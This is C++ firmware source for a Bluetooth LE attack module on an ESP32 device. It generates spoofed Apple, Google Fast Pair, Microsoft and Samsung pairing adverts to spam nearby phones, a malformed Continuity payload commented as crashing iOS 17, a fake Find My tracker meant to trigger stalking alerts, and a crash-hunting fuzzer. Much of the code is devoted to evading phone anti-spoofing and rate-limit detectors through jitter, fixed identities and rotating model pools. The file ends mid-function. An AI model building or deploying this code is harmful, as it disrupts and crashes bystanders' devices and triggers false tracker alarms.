/**
 * @file BleSpamModule.cpp
 * @brief BLE pop-up spam payload generators + broadcast task.
 *
 * Reuses the proven non-connectable rotating-NRPA advertising path (same as
 * SpamModule's BLE name spam) so it coexists with the companion-app link. Each loop
 * builds one crafted advertisement, assigns a fresh random NRPA address (so every
 * pop-up looks like a new device), and re-advertises.
 *
 * Payload byte templates ported from open-source references (see header):
 *   - Apple Continuity (proximity-pair 0x07, nearby-action 0x0F, nearby-info 0x10)
 *     and the iOS-17 crash variant — fl-BLE_SPAM / furiousMAC / AppleJuice.
 *   - Google Fast Pair (service 0xFE2C + 24-bit model id).
 *   - Microsoft Swift Pair (company 0x0006 beacon).
 *   - Samsung EasySetup Buds (31 B) / Watch (15 B), company 0x0075.
 */
#include "BleSpamModule.h"
#include "SpamModule.h"
#include <NimBLEDevice.h>
#include <esp_random.h>
#include <string.h>
#include "esp_log.h"

// Not exposed on our include path (same extern as SpamModule).
extern "C" int ble_hs_id_set_rnd(const uint8_t *rnd_addr);
// Clear/replace the scan-response payload. Our spoofed adverts are ADV_SCAN_IND (scannable);
// without this, NimBLE answers active scans with the device's "SleazyCrow" Complete Local Name.
extern "C" int ble_gap_adv_rsp_set_data(const uint8_t *data, int data_len);

static const char* TAG = "BleSpam";

#define COUNTOF(a) (sizeof(a) / sizeof((a)[0]))

// ── state ────────────────────────────────────────────────────────────────────
static volatile bool     s_running = false;
static volatile uint8_t  s_attack  = 0;
static volatile uint32_t s_packets = 0;
static TaskHandle_t      s_task    = nullptr;

// Live tuning knobs (max-popup research). Defaults = the proven baseline.
static volatile uint8_t  s_intervalMs   = 20;   // 5..250
static volatile uint8_t  s_macHold      = 1;    // ads per NRPA address
static volatile uint8_t  s_appleVariant = 3;    // 0 prox01 · 1 prox07 · 2 action · 3 cycle
static volatile uint8_t  s_actionCode   = 0;    // 0 = round-robin all actions; nonzero = fixed code (banner-vs-card research)
static volatile uint16_t s_dwellMs      = 0;    // stealth: ms one identity is on air (0 = interleave)

// Duty-cycle pacing (long-run sustain): advertise for s_burstSec, then go radio-silent for
// s_quietSec, repeat. The quiet gap lets the phone's rate/reputation accumulator decay so the
// spoofing detector doesn't lock the flood out after ~1 min of continuous ads — popups come in
// waves over many minutes instead of a short burst that dies. 0 burst = continuous (legacy).
static volatile uint8_t  s_burstSec     = 0;
static volatile uint8_t  s_quietSec     = 0;

static inline uint8_t rnd8() { return (uint8_t)(esp_random() & 0xFF); }

// Deterministic PRNG for the fuzzer (xorshift32) so a run is reproducible from its seed.
static uint32_t s_fuzzState = 0;
static uint32_t s_fuzzSeed  = 0x1BADF00D;
static uint32_t s_fuzzIdx   = 0;
static inline uint32_t fuzzRand() {
    uint32_t x = s_fuzzState;
    x ^= x << 13; x ^= x >> 17; x ^= x << 5;
    return s_fuzzState = x;
}

static void rotateMac() {
    uint8_t v[6];
    for (int i = 0; i < 6; i++) v[i] = rnd8();
    v[5] &= 0x3F;                       // NRPA (top two bits 00)
    ble_hs_id_set_rnd(v);
}

// ── payload tables ───────────────────────────────────────────────────────────
// Apple Continuity message type IDs (furiousMAC/continuity)
static const uint8_t APPLE_PROX_PAIR  = 0x07;
static const uint8_t APPLE_NEARBY_ACT = 0x0F;
static const uint8_t APPLE_NEARBY_INF = 0x10;

// Proximity-pair device model codes (big-endian in packet). AirPods / Beats / AirTag.
static const uint16_t APPLE_MODELS[] = {
    0x0E20, // AirPods Pro
    0x0620, // Beats Solo 3
    0x0A20, // AirPods Max
    0x1020, // Beats Flex
    0x0055, // AirTag
    0x0030, // Hermes AirTag
    0x0220, // AirPods
    0x0F20, // AirPods 2nd Gen
    0x1320, // AirPods 3rd Gen
    0x1420, // AirPods Pro 2nd Gen
    0x0320, // Powerbeats 3
    0x0B20, // Powerbeats Pro
    0x0C20, // Beats Solo Pro
    0x1120, // Beats Studio Buds
    0x0520, // Beats X
    0x0920, // Beats Studio 3
    0x1720, // Beats Studio Pro
    0x1220, // Beats Fit Pro
    0x1620, // Beats Studio Buds+
};

// Nearby-action codes: device-setup / transfer prompts.
static const uint8_t APPLE_ACTIONS[] = {
    0x13, // AppleTV AutoFill
    0x27, // AppleTV Connecting...
    0x20, // Join This AppleTV?
    0x19, // AppleTV Audio Sync
    0x1E, // AppleTV Color Balance
    0x09, // Setup New iPhone
    0x02, // Transfer Phone Number
    0x0B, // HomePod Setup
    0x01, // Setup New AppleTV
    0x06, // Pair AppleTV
    0x0D, // HomeKit AppleTV Setup
    0x2B, // AppleID for AppleTV?
};

// Google Fast Pair 24-bit model ids (genuine device set + one benign debug popup).
static const uint32_t FASTPAIR_MODELS[] = {
    0xCD8256, // Bose NC 700
    0xF52494, // JBL Buds Pro
    0x718FA4, // JBL Live 300TWS
    0x821F66, // JBL Flip 6
    0x92BBBD, // Pixel Buds
    0x92ADC9, // "Ton Upgrade Netflix" debug popup
};

// Swift Pair display names (benign).
static const char* SWIFTPAIR_NAMES[] = {
    "Sleazy Crow", "AirPods Pro", "Surface Pen", "Galaxy Buds", "Wireless Mouse",
};

// Samsung EasySetup Buds model ids (24-bit).
static const uint32_t SAMSUNG_BUDS[] = {
    0xEE7A0C, 0x9D1700, 0x39EA48, 0xA7C62C, 0x850116, 0x3D8F41, 0x3B6D02, 0xAE063C,
    0xB8B905, 0xEAAA17, 0xD30704, 0x9DB006, 0x101F1A, 0x859608, 0x8E4503, 0x2C6740,
    0x3F6718, 0x42C519, 0xAE073A, 0x011716,
};
// Samsung EasySetup Watch model ids (8-bit).
static const uint8_t SAMSUNG_WATCH[] = {
    0x1A, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09, 0x0A, 0x0B, 0x0C, 0x11, 0x12,
    0x13, 0x14, 0x15, 0x16, 0x17, 0x18, 0xE4, 0xE5, 0x1B, 0x1C, 0x1D, 0x1E, 0x20, 0xEC, 0xEF,
};

// ── generators (each returns the advertisement length written into p) ────────
static int mkAppleProx(uint8_t* p, uint8_t prefixWant) {
    static uint8_t ix = 0;
    uint16_t model = APPLE_MODELS[ix++ % COUNTOF(APPLE_MODELS)];   // round-robin: hit every model
    // AirTags force 0x05; otherwise honour the tuning (0x01 battery popup / 0x07 setup prompt).
    uint8_t prefix = (model == 0x0055 || model == 0x0030) ? 0x05 : prefixWant;
    int i = 0;
    p[i++] = 30;                 // AD length (total 31)
    p[i++] = 0xFF;               // Manufacturer Specific
    p[i++] = 0x4C; p[i++] = 0x00;// Apple company id 0x004C
    p[i++] = APPLE_PROX_PAIR;    // Continuity type 0x07
    p[i++] = 25;                 // Continuity length
    p[i++] = prefix;             // 0x01 paired / 0x05 airtag
    p[i++] = (model >> 8) & 0xFF;
    p[i++] = model & 0xFF;
    p[i++] = 0x55;               // status
    p[i++] = (uint8_t)(((esp_random() % 10) << 4) | (esp_random() % 10)); // buds battery
    p[i++] = (uint8_t)(((esp_random() % 8) << 4) | (esp_random() % 10));  // charge + case
    p[i++] = rnd8();             // lid open counter
    p[i++] = 0x00;               // device color
    p[i++] = 0x00;
    for (int k = 0; k < 16; k++) p[i++] = rnd8();  // encrypted payload
    return i;                    // 31
}

// Build a nearby-action advert for a SPECIFIC action code (shared by the round-robin
// path and the fixed-cast scheduler).
static int mkAppleActionCode(uint8_t* p, uint8_t action) {
    uint8_t flag = 0xC0;
    if (action == 0x20 && (esp_random() & 1)) flag--;        // more spam for Join AppleTV
    if (action == 0x09 && (esp_random() & 1)) flag = 0x40;   // glitched Setup New Device
    int i = 0;
    p[i++] = 10;                 // AD length (total 11)
    p[i++] = 0xFF;
    p[i++] = 0x4C; p[i++] = 0x00;
    p[i++] = APPLE_NEARBY_ACT;   // 0x0F
    p[i++] = 5;
    p[i++] = flag;
    p[i++] = action;
    p[i++] = rnd8(); p[i++] = rnd8(); p[i++] = rnd8();  // auth tag
    return i;                    // 11
}

static int mkAppleAction(uint8_t* p) {
    static uint8_t ix = 0;
    // Fixed code (banner-vs-card research) when set, else round-robin every action.
    uint8_t action = s_actionCode ? s_actionCode : APPLE_ACTIONS[ix++ % COUNTOF(APPLE_ACTIONS)];
    return mkAppleActionCode(p, action);
}

static int mkAppleCrash(uint8_t* p) {
    uint8_t action = APPLE_ACTIONS[esp_random() % COUNTOF(APPLE_ACTIONS)];
    uint8_t flag = 0xC0;
    if (action == 0x20 && (esp_random() & 1)) flag--;
    if (action == 0x09 && (esp_random() & 1)) flag = 0x40;
    int i = 0;
    p[i++] = 16;                 // AD length (total 17)
    p[i++] = 0xFF;
    p[i++] = 0x4C; p[i++] = 0x00;
    p[i++] = APPLE_NEARBY_ACT;   // 0x0F
    p[i++] = 0x05;
    p[i++] = flag;
    p[i++] = action;
    p[i++] = rnd8(); p[i++] = rnd8(); p[i++] = rnd8();
    p[i++] = 0x00; p[i++] = 0x00;
    p[i++] = APPLE_NEARBY_INF;   // 0x10 — malformed trailer that crashes iOS 17
    p[i++] = rnd8(); p[i++] = rnd8(); p[i++] = rnd8();
    return i;                    // 17
}

static int mkFastpairModel(uint8_t* p, uint32_t id) {
    int i = 0;
    p[i++] = 0x03; p[i++] = 0x03; p[i++] = 0x2C; p[i++] = 0xFE;  // Service UUID list 0xFE2C
    p[i++] = 0x06; p[i++] = 0x16; p[i++] = 0x2C; p[i++] = 0xFE;  // Service data
    p[i++] = (id >> 16) & 0xFF;
    p[i++] = (id >> 8) & 0xFF;
    p[i++] = id & 0xFF;
    p[i++] = 0x02; p[i++] = 0x0A; p[i++] = (uint8_t)((esp_random() % 120) - 100); // tx power
    return i;                    // 14
}
static int mkFastpair(uint8_t* p) {
    static uint8_t ix = 0;
    return mkFastpairModel(p, FASTPAIR_MODELS[ix++ % COUNTOF(FASTPAIR_MODELS)]);  // round-robin
}

// ── STEALTH realistic-device mode (anti-spoofing evasion) ────────────────────
// A small set of persistent fake devices: each keeps ONE fixed address and ONE genuine
// registered model id for the whole session, advertising at a realistic cadence — so the
// phone sees "a few real earbuds in pairing mode", not a model id churning across addresses.
#define MAX_VDEV 16
// Genuine registered Fast Pair model ids only (real devices Google knows).
static const uint32_t FASTPAIR_REAL[] = {
    0xCD8256, // Bose NC 700
    0xF52494, // JBL Buds Pro
    0x718FA4, // JBL Live 300TWS
    0x821F66, // JBL Flip 6
    0x92BBBD, // Pixel Buds
};
static uint8_t  s_vdevAddr[MAX_VDEV][6];
static uint32_t s_vdevModel[MAX_VDEV];
static uint8_t  s_vdevCount = 0;

static void buildVirtualDevices(uint8_t k, const uint32_t* pool, uint16_t poolN) {
    if (k < 1) k = 8;
    if (k > MAX_VDEV) k = MAX_VDEV;
    s_vdevCount = k;
    for (uint8_t i = 0; i < k; i++) {
        for (int b = 0; b < 6; b++) s_vdevAddr[i][b] = rnd8();
        s_vdevAddr[i][5] |= 0xC0;  // random-static (top bits 11); FIXED for the session
        s_vdevModel[i] = pool[i % poolN];
    }
}

// ── ROLLING-IDENTITY sustained stealth (anti-spoofing + anti-cooldown) ───────
// This is the FASTPAIR_REAL bypass EXTENDED IN TIME — nothing about how an identity is put
// on air changes. Each cast member is still a stable identity: ONE fixed random-static
// address + ONE genuine registered model + jittered dwell + ±25% cadence jitter (the proven
// anti-periodicity). The ONLY addition: the fixed cast goes stale once every model has fired
// its half-sheet (Google's per-model re-show cooldown ~ caps the burst at ~10/min and then it
// dies). So we keep the cast SMALL (<=4, under the distinct-model clamp) but continuously
// RETIRE an identity after it has dwelled long enough to fire, and replace it with a FRESH
// genuine model from a LARGE pool that has NOT been seen within the cooldown window. New
// faces arrive faster than any model's cooldown expires → always a new arrival worth a
// half-sheet → the flood is SUSTAINED instead of bursting.
//
// Genuine registered Fast Pair model ids (high-entropy, real premium brands so the sheet
// shows a believable name). Sourced from the public Fast Pair device list this suite already
// ports from; the first five are the proven-genuine FASTPAIR_REAL set. Any entry that never
// fires in scanner-verified testing is just a dud to prune — the mode self-validates.
static const uint32_t ROLL_POOL[] = {
    0xCD8256, // Bose NC 700            (proven)
    0xF52494, // JBL Buds Pro           (proven)
    0x718FA4, // JBL Live 300TWS        (proven)
    0x821F66, // JBL Flip 6             (proven)
    0x92BBBD, // Pixel Buds             (proven)
    0xD446A7, // Sony WH-1000XM5
    0x2D7A23, // Sony WF-1000XM4
    0x0E30C3, // Razer Hammerhead TWS
    0x72EF8D, // Razer Hammerhead TWS X
    0x72FB00, // Soundcore Spirit Pro GVA
    0x01EEB4, // Sony WH-1000XM4
    0x02D815, // Audio-Technica ATH-CK1TW
    0x038CC7, // JBL TUNE760NC
    0x02DD4F, // JBL TUNE770NC
    0x02C95C, // Sony WH-1000XM2
    0x02F637, // JBL LIVE FLEX
    0x02D886, // JBL REFLECT MINI NC
    0x04ACFC, // JBL WAVE BEAM
    0x04AFB8, // JBL TUNE 720BT
    0x05C452, // JBL LIVE220BT
    0x1E955B, // Sony WI-1000XM2
    0x1ED9F9, // JBL WAVE FLEX
    0x1EE890, // Audio-Technica ATH-CKS30TW
    0x1EEDF5, // Teufel REAL BLUE TWS 3
    0x1F181A, // Sony LinkBuds S
    0x1F2E13, // Jabra Elite 2
    0x1FBB50, // Sony WF-C700N
    0x1FF8FA, // JBL REFLECT MINI NC
    0x202B3D, // Amazfit PowerBuds
    0x008F7D, // soundcore Glow Mini
    0x038F16, // Beats Studio Buds
    0x03C99C, // MOTO BUDS 135
    0x0582FD, // Pixel Buds
    0x058D08, // Sony WH-1000XM4
    0x06AE20, // Galaxy S21 5G
    0x06D8FC, // soundcore Liberty 4 NC
    0x07A41C, // Sony WF-C700N
    0x0577B1, // Galaxy S23 Ultra
    0x05A9BC, // Galaxy S20+
    0x00AA48, // Jabra Elite 2
    0x04AA91, // B&O Beoplay H4
    0x1EC95C, // Sony WF-SP700N
    0x05AA91, // B&O Beoplay E6
    0x03C95C, // Sony WH-1000XM2
};
#define ROLL_MAX_STAGE 8   // hard cap; research clamp sits between 4 and 5 → keep cast <=4

// Genuine Fast Pair WATCH model ids (UNIVERSAL — render on every GMS Android, not Samsung-only).
// Watch pairing cards dwell on screen longer than the earbud half-sheet, so fewer re-ads are
// needed to keep one up → less ad traffic → the anti-spam rate filter trips slower. ATTACK_
// FASTPAIR_WATCH (0x0A) rolls through ALL of these with the same scheduler as 0x09.
static const uint32_t FASTPAIR_WATCH[] = {
    0x1F1101, // TAG Heuer Calibre E4 45mm
    0x057802, // TicWatch Pro 5
    0x6AD226, // TicWatch Pro 3
    0x8B5A7B, // TicWatch Pro 3 GPS
    0xDF42DE, // TAG Heuer Calibre E4 42mm
    0xE5440B, // TAG Heuer Calibre E4 45mm (alt registration)
};

// Active rolling pool (earbuds for 0x09, watches for 0x0A). Chosen at start().
static const uint32_t* s_rollPool  = ROLL_POOL;
static uint16_t        s_rollPoolN = (uint16_t)COUNTOF(ROLL_POOL);

#define ROLL_SHOWS 2       // dwell windows an identity is shown before it retires (fires ~1-2×)
struct RollSlot {
    uint8_t  addr[6];   // FIXED random-static address for this identity's whole lifetime
    uint16_t poolIdx;   // index into ROLL_POOL — the genuine model currently on air
    uint8_t  showsLeft; // dwell windows left before this slot retires + takes a fresh model
};
static RollSlot s_roll[ROLL_MAX_STAGE];
static uint8_t  s_rollStage        = 3;      // cast members on air at once (<=4 stays clean)
static volatile uint32_t s_rollCooldownMs = 45000;  // per-model re-show window (measured ~30-45s)
static uint32_t s_rollLastSeen[COUNTOF(ROLL_POOL)];  // millis a model last left/entered the stage

// ── Apple fixed-cast (0x0C) ─ small set of STABLE-MAC Continuity "devices" ───────
// Each slot holds a fixed address for its lifetime and fires ONE action code; when
// its show-budget runs out it retires — fresh address + next action code rotates in.
// Looks like a few real nearby Apple devices appearing/leaving, not a MAC-churn storm.
struct AppleSlot { uint8_t addr[6]; uint8_t actIdx; uint8_t showsLeft; };
static AppleSlot s_apple[ROLL_MAX_STAGE];
static uint8_t   s_appleCast   = 3;   // devices on air at once (tune via macHold)
static uint8_t   s_appleActNext = 0;  // next APPLE_ACTIONS index to hand to a retiring slot
static void appleFixedInit(uint8_t cast) {
    if (cast < 1) cast = 1;
    if (cast > ROLL_MAX_STAGE) cast = ROLL_MAX_STAGE;
    s_appleCast = cast; s_appleActNext = 0;
    for (uint8_t i = 0; i < cast; i++) {
        for (int b = 0; b < 6; b++) s_apple[i].addr[b] = rnd8();
        s_apple[i].addr[5] |= 0xC0;                              // random-static
        s_apple[i].actIdx    = s_appleActNext++ % COUNTOF(APPLE_ACTIONS);
        s_apple[i].showsLeft = ROLL_SHOWS;
    }
}

// Pick a genuine model that is NOT currently on stage and NOT seen within the cooldown window.
// Among all cooled, off-stage candidates choose at random (no periodicity); if none has cooled
// yet, fall back to the single least-recently-seen off-stage model.
static uint16_t rollPickFresh() {
    uint32_t now = millis();
    uint16_t N = s_rollPoolN;
    uint16_t cooled[COUNTOF(ROLL_POOL)]; uint16_t nc = 0;
    uint16_t oldest = 0; uint32_t oldestSeen = 0xFFFFFFFFu; bool haveOld = false;
    for (uint16_t i = 0; i < N; i++) {
        bool onStage = false;
        for (uint8_t s = 0; s < s_rollStage; s++)
            if (s_roll[s].poolIdx == i) { onStage = true; break; }
        if (onStage) continue;
        uint32_t seen = s_rollLastSeen[i];
        if (seen == 0 || (now - seen) >= s_rollCooldownMs) cooled[nc++] = i;
        if (!haveOld || seen < oldestSeen) { oldestSeen = seen; oldest = i; haveOld = true; }
    }
    if (nc > 0) return cooled[esp_random() % nc];
    return oldest;   // every off-stage model is still cooling → reuse the stalest one
}

// Stand up the initial cast: `stage` distinct genuine identities, each a fixed random-static
// address + a fresh pool model. Staggered show-budgets so members don't all retire at once.
static void rollInit(uint8_t stage) {
    if (stage < 1) stage = 3;
    if (stage > ROLL_MAX_STAGE) stage = ROLL_MAX_STAGE;
    s_rollStage = stage;
    for (uint16_t i = 0; i < s_rollPoolN; i++) s_rollLastSeen[i] = 0;
    for (uint8_t s = 0; s < ROLL_MAX_STAGE; s++) s_roll[s].poolIdx = 0xFFFF;  // sentinel = empty
    for (uint8_t s = 0; s < stage; s++) {
        uint16_t idx = rollPickFresh();
        s_roll[s].poolIdx = idx;
        s_rollLastSeen[idx] = millis();
        for (int b = 0; b < 6; b++) s_roll[s].addr[b] = rnd8();
        s_roll[s].addr[5] |= 0xC0;                  // random-static, fixed for this identity
        s_roll[s].showsLeft = (uint8_t)(1 + (s % ROLL_SHOWS));  // stagger first retirements
    }
}

static int mkSwiftpair(uint8_t* p) {
    static uint8_t ix = 0;
    const char* name = SWIFTPAIR_NAMES[ix++ % COUNTOF(SWIFTPAIR_NAMES)];   // round-robin
    uint8_t nl = (uint8_t)strlen(name);
    if (nl > 24) nl = 24;
    int i = 0;
    p[i++] = (uint8_t)(6 + nl);  // AD length (total 7 + nl)
    p[i++] = 0xFF;
    p[i++] = 0x06; p[i++] = 0x00;// Microsoft company id 0x0006
    p[i++] = 0x03;               // Beacon id
    p[i++] = 0x00;               // Beacon sub scenario
    p[i++] = 0x80;               // reserved RSSI byte
    memcpy(p + i, name, nl); i += nl;
    return i;
}

static int mkSamsung(uint8_t* p) {
    static uint8_t tick = 0;
    static uint8_t bi = 0, wi = 0;
    if (tick++ & 1) {
        // Buds — 31 bytes
        static const uint8_t t[31] = {
            0x1B, 0xFF, 0x75, 0x00, 0x42, 0x09, 0x81, 0x02, 0x14, 0x15, 0x03, 0x21, 0x01, 0x09,
            0x00, 0x00, 0x01, 0x00, 0x06, 0x3C, 0x94, 0x8E, 0x00, 0x00, 0x00, 0x00, 0xC7, 0x00,
            0x10, 0xFF, 0x75,
        };
        uint32_t model = SAMSUNG_BUDS[bi++ % COUNTOF(SAMSUNG_BUDS)];   // round-robin
        memcpy(p, t, 31);
        p[14] = (model >> 16) & 0xFF;
        p[15] = (model >> 8) & 0xFF;
        p[17] = model & 0xFF;
        return 31;
    }
    // Watch — 15 bytes
    static const uint8_t t[15] = {
        0x0E, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00, 0x01, 0x01, 0xFF, 0x00, 0x00, 0x43, 0x00,
    };
    uint8_t model = SAMSUNG_WATCH[wi++ % COUNTOF(SAMSUNG_WATCH)];   // round-robin
    memcpy(p, t, 15);
    p[14] = model;
    return 15;
}

// ── Apple Find My offline-finding (unknown-tracker alert) ────────────────────
// Stable advertised key for the whole session = looks like ONE separated tracker that keeps
// showing up near the target → trips DULT / "unknown tracker" (Android) + "Found Moving With
// You" (iOS). OpenHaystack wire format; the BLE MAC is derived from the key (top 2 bits forced).
static uint8_t s_fmKey[28];
static uint8_t s_fmAddr[6];
static void trackerInit() {
    for (int i = 0; i < 28; i++) s_fmKey[i] = rnd8();
    s_fmKey[0] |= 0xC0;                       // random-static top bits (also used in the MAC)
    // NimBLE addr is little-endian: addr[5] = key[0] (MSB over the air) ... addr[0] = key[5].
    s_fmAddr[5] = s_fmKey[0];
    s_fmAddr[4] = s_fmKey[1];
    s_fmAddr[3] = s_fmKey[2];
    s_fmAddr[2] = s_fmKey[3];
    s_fmAddr[1] = s_fmKey[4];
    s_fmAddr[0] = s_fmKey[5];
}
static int mkFindMy(uint8_t* p) {
    int i = 0;
    p[i++] = 0x1E;                 // AD length (30 bytes follow)
    p[i++] = 0xFF;                 // manufacturer-specific data
    p[i++] = 0x4C; p[i++] = 0x00;  // Apple company id 0x004C
    p[i++] = 0x12;                 // Find My offline-finding type
    p[i++] = 0x19;                 // offline-finding payload length (25)
    p[i++] = 0x00;                 // status byte
    memcpy(p + i, s_fmKey + 6, 22); i += 22;  // advertised key bytes 6..27
    p[i++] = (uint8_t)(s_fmKey[0] >> 6);      // key bits 0..1
    p[i++] = 0x00;                 // hint
    return i;                      // 31 bytes total
}

// ── crash-hunt fuzzer (malformed Apple Continuity) ───────────────────────────
// Targets the iOS parser-bug class the old crash lived in. Strategy via `strat`:
//  0 length-mismatch · 1 nearby-action-mutate · 2 stacked-inconsistent · 3 oversize/truncate · 4 cycle
// Uses the deterministic PRNG so the whole run replays from its seed.
static int mkFuzz(uint8_t* p, uint8_t strat) {
    if (strat >= 4) strat = fuzzRand() % 4;
    int i = 0;
    p[i++] = 0;                    // AD length (byte 0) — set at the end, sometimes wrong on purpose
    p[i++] = 0xFF;
    p[i++] = 0x4C; p[i++] = 0x00;  // Apple company id
    switch (strat) {
    case 0: {  // length-mismatch: the continuity-length byte lies about the body it precedes
        p[i++] = (fuzzRand() & 1) ? 0x07 : 0x0F;
        p[i++] = (uint8_t)(fuzzRand() & 0xFF);          // claimed length (lies)
        uint8_t body = 3 + (fuzzRand() % 18);
        for (int k = 0; k < body; k++) p[i++] = (uint8_t)fuzzRand();
        break;
    }
    case 1: {  // nearby-action mutate (old crash family)
        p[i++] = 0x0F;
        p[i++] = (uint8_t)(fuzzRand() & 0xFF);          // continuity length (often wrong)
        p[i++] = (uint8_t)(fuzzRand() & 0xFF);          // action flags
        p[i++] = (uint8_t)(fuzzRand() % 0x40);          // action type (incl. undefined)
        uint8_t extra = fuzzRand() % 16;
        for (int k = 0; k < extra; k++) p[i++] = (uint8_t)fuzzRand();
        break;
    }
    case 2: {  // stacked inconsistent lengths (iOS-17 crash family: action + info)
        p[i++] = 0x0F; p[i++] = 0x05;
        p[i++] = (uint8_t)(fuzzRand() & 0xFF); p[i++] = (uint8_t)(fuzzRand() % 0x40);
        p[i++] = (uint8_t)fuzzRand(); p[i++] = (uint8_t)fuzzRand(); p[i++] = (uint8_t)fuzzRand();
        p[i++] = 0x10;                                  // nearby-info type
        p[i++] = (uint8_t)(0x08 + (fuzzRand() % 0x10)); // lies (overruns the real body)
        uint8_t extra = fuzzRand() % 6;
        for (int k = 0; k < extra; k++) p[i++] = (uint8_t)fuzzRand();
        break;
    }
    default: {  // 3 oversize/truncate toward the 31-byte edge
        uint8_t t = fuzzRand() % 3; p[i++] = (t == 0) ? 0x07 : (t == 1 ? 0x0F : 0x10);
        p[i++] = (uint8_t)(fuzzRand() % 30);            // claimed length
        uint8_t body = fuzzRand() % 28;
        for (int k = 0; k < body && i < 31; k++) p[i++] = (uint8_t)fuzzRand();
        break;
    }
    }
    if (i > 31) i = 31;                                 // legacy adv cap (controller enforces anyway)
    if (fuzzRand() % 4 == 0) p[0] = (uint8_t)(fuzzRand() & 0xFF);  // 1-in-4: lie about AD length too
    else p[0] = (uint8_t)(i - 1);
    return i;
}

// ── dispatch ─────────────────────────────────────────────────────────────────
int BleSpamModule::buildPacket(uint8_t attack, uint8_t* buf) {
    if (attack == ATTACK_KITCHEN_SINK) {
        // Round-robin every protocol so each platform is hit every cycle (Apple 2x — two popups).
        static const uint8_t pool[] = {
            ATTACK_APPLE, ATTACK_APPLE, ATTACK_APPLE_CRASH,
            ATTACK_FASTPAIR, ATTACK_SWIFTPAIR, ATTACK_SAMSUNG,
        };
        static uint8_t ks = 0;
        attack = pool[ks++ % COUNTOF(pool)];
    }
    switch (attack) {
    case ATTACK_APPLE: {
        uint8_t v = s_appleVariant;
        if (v == 3) { static uint8_t t = 0; v = t++ % 3; }   // cycle prox01 / prox07 / action
        switch (v) {
        case 0:  return mkAppleProx(buf, 0x01);   // battery/paired popup
        case 1:  return mkAppleProx(buf, 0x07);   // "Not Your AirPods" setup prompt (louder)
        default: return mkAppleAction(buf);       // Setup New iPhone / Transfer Number etc.
        }
    }
    case ATTACK_APPLE_CRASH:  return mkAppleCrash(buf);
    case ATTACK_FASTPAIR:     return mkFastpair(buf);
    case ATTACK_SWIFTPAIR:    return mkSwiftpair(buf);
    case ATTACK_SAMSUNG:      return mkSamsung(buf);
    default:                  return 0;
    }
}

// ── broadcast task ───────────────────────────────────────────────────────────
void BleSpamModule::task(void*) {
    uint8_t buf[40];
    struct ble_gap_adv_params pr;
    memset(&pr, 0, sizeof(pr));
    pr.conn_mode = BLE_GAP_CONN_MODE_NON;
    pr.disc_mode = BLE_GAP_DISC_MODE_GEN;
    // Fastest spec-clean non-connectable interval (100 ms = 0x00A0 units of 0.625 ms); the
    // first event fires immediately on all 3 primary channels, so each fresh-MAC start airs
    // at once. The loop cadence below is the real new-device rate limiter.
    pr.itvl_min = 0x00A0;
    pr.itvl_max = 0x00A0;
    uint32_t n = 0;
    uint32_t nextSwitch = 0;    // stealth: jittered identity-rotation deadline
    uint8_t  curIdx = 0;
    uint32_t paceNext = 0;      // duty-cycle: next burst/quiet flip deadline
    bool     paceQuiet = false; // currently in a radio-silent quiet gap
    // BT-POLLUTION FIX: strip the scan response for the whole spam session. Our adverts are
    // ADV_SCAN_IND, and NimBLE's scan response still carries the real device name "SleazyCrow"
    // (NimBLEDevice::init), so every spoofed random MAC answered an active scan with
    // "SleazyCrow" — phones cached hundreds of phantom "SleazyCrow" devices, polluting the BT
    // stack and later breaking the app's reconnect. Nameless scan response = no masquerade.
    // stop()/bleAdvRestore rebuild the real scan response for the connectable control advert.
    ble_gap_adv_stop();
    ble_gap_adv_rsp_set_data(nullptr, 0);
    while (s_running) {
        uint8_t iv = s_intervalMs < 5 ? 5 : s_intervalMs;   // tunable cadence (max-popup research)

        // DUTY-CYCLE pacing (long-run sustain): advertise s_burstSec, then go radio-silent
        // s_quietSec so the phone's rate/reputation accumulator decays and popups keep coming in
        // waves over many minutes. Applies to every attack; 0 burst = continuous (legacy path).
        if (s_burstSec) {
            uint32_t now = millis();
            if (paceNext == 0) { paceNext = now + (uint32_t)s_burstSec * 1000; paceQuiet = false; }
            if ((int32_t)(now - paceNext) >= 0) {
                paceQuiet = !paceQuiet;
                uint8_t span = paceQuiet ? s_quietSec : s_burstSec;
                paceNext = now + (uint32_t)(span ? span : 1) * 1000;
                if (paceQuiet) ble_gap_adv_stop();          // go silent for the quiet gap
            }
            if (paceQuiet) { vTaskDelay(pdMS_TO_TICKS(100)); continue; }
        }

        // STEALTH mode: cycle persistent stable identities (fixed addr + fixed real model).
        if (s_attack == ATTACK_FASTPAIR_REAL || s_attack == ATTACK_FASTPAIR_WATCH_FIXED) {
            if (s_vdevCount == 0) { vTaskDelay(pdMS_TO_TICKS(50)); continue; }
            // Dwell with JITTER: one identity on air per window, but the window length and the
            // per-ad cadence are randomized so there's no clean period for an anti-spam
            // periodicity detector to lock onto. 0 dwell = classic per-ad interleave.
            uint8_t idx;
            if (s_dwellMs) {
                if ((int32_t)(millis() - nextSwitch) >= 0) {
                    curIdx = (uint8_t)((curIdx + 1) % s_vdevCount);
                    uint32_t jit = s_dwellMs / 2 + (esp_random() % s_dwellMs);  // 0.5x..1.5x dwell
                    nextSwitch = millis() + jit;
                }
                idx = curIdx;
            } else {
                idx = (uint8_t)(n % s_vdevCount);
            }
            int len = mkFastpairModel(buf, s_vdevModel[idx]);
            ble_gap_adv_stop();
            ble_hs_id_set_rnd(s_vdevAddr[idx]);   // THIS device's FIXED address — no churn
            if (ble_gap_adv_set_data(buf, len) == 0 &&
                ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &pr, NULL, NULL) == 0) {
                s_packets++;
            }
            n++;
            uint8_t jiv = (uint8_t)(iv - iv / 4 + (esp_random() % (iv / 2 + 1)));  // ±25% cadence
            vTaskDelay(pdMS_TO_TICKS(jiv < 5 ? 5 : jiv));
            continue;
        }

        // ROLLING IDENTITY: aired EXACTLY like FASTPAIR_REAL's dwell path — ONE stable identity on
        // air at a time, its FIXED address held for the whole jittered dwell window (NOT round-
        // robined per ad; rapid address switching is the churn signal anti-spoof blocks on). The
        // ONLY addition: on a dwell boundary we advance to the next cast slot, and a slot that has
        // used up its show-budget RETIRES — a fresh genuine model (not seen within cooldown) takes
        // it with a brand-new fixed address. So at any instant 1 device is on air, within a window
        // only `stage` distinct (clamp-safe), but membership rolls so no model dead-ends on its
        // per-model cooldown → the flood is sustained instead of plateauing.
        if (s_attack == ATTACK_FASTPAIR_ROLL || s_attack == ATTACK_FASTPAIR_WATCH) {
